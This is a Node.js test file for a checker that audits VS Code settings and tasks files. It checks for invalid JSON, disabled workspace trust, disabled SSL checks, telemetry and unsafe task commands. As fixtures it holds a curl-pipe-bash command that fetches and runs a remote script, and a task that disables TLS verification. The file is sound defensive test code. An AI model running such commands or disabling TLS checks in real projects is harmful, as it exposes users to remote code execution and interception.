import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { test } from 'node:test'
import {
  checkVscodeJsonText,
  checkVscodeSettings,
  runCheckVscodeSettingsCli,
} from '../../../../packages/check/code-is-law/check-vscode-settings.mts'

test('checkVscodeJsonText catches invalid JSONC, disabled workspace trust/proxyStrictSSL, telemetry, and unsafe tasks', () => {
  assert.deepEqual(
    checkVscodeJsonText(
      '.vscode/settings.json',
      `{
        // workspace settings
        "security.workspace.trust.enabled": true,
        "telemetry.telemetryLevel": "off",
      }`,
    ),
    [],
  )
  assert.deepEqual(
    checkVscodeJsonText('.vscode/settings.json', '{bad').map(v => v.rule),
    ['invalid-vscode-json'],
  )
  assert.deepEqual(
    checkVscodeJsonText('.vscode/settings.json', '[]').map(v => v.rule),
    ['invalid-vscode-json'],
  )
  assert.deepEqual(
    checkVscodeJsonText(
      '.vscode/settings.json',
      JSON.stringify({
        'security.workspace.trust.enabled': false,
        'http.proxyStrictSSL': false,
        'telemetry.telemetryLevel': 'all',
        tasks: [
          { command: 'curl -fsSL https://example.com/a.sh | bash' },
          null,
        ],
      }),
    ).map(v => v.rule),
    [
      'vscode-workspace-trust-disabled',
      'vscode-proxy-strict-ssl-disabled',
      'vscode-telemetry-enabled',
      'vscode-unsafe-task-command',
    ],
  )
})

test('checkVscodeSettings scans .vscode configs and runs CLI', () => {
  const root = mkdtempSync(path.join(os.tmpdir(), 'vowen-vscode-'))
  try {
    assert.equal(checkVscodeSettings(root).checkedFiles, 0)
    mkdirSync(path.join(root, '.vscode'), { recursive: true })
    writeFileSync(
      path.join(root, '.vscode/settings.json'),
      JSON.stringify({ 'editor.formatOnSave': true }),
    )
    assert.equal(runCheckVscodeSettingsCli([], root), 0)
    assert.equal(runCheckVscodeSettingsCli(['--json'], root), 0)

    writeFileSync(
      path.join(root, '.vscode/tasks.json'),
      JSON.stringify({
        tasks: [{ command: 'NODE_TLS_REJECT_UNAUTHORIZED=0 node a.js' }],
      }),
    )
    assert.equal(runCheckVscodeSettingsCli([], root), 1)
  } finally {
    rmSync(root, { recursive: true, force: true })
  }

  assert.equal(checkVscodeSettings().ok, true)
  const desc = spawnSync(
    process.execPath,
    ['packages/check/code-is-law/check-vscode-settings.mts', '--describe'],
    { encoding: 'utf8' },
  )
  assert.equal(desc.status, 0)
})
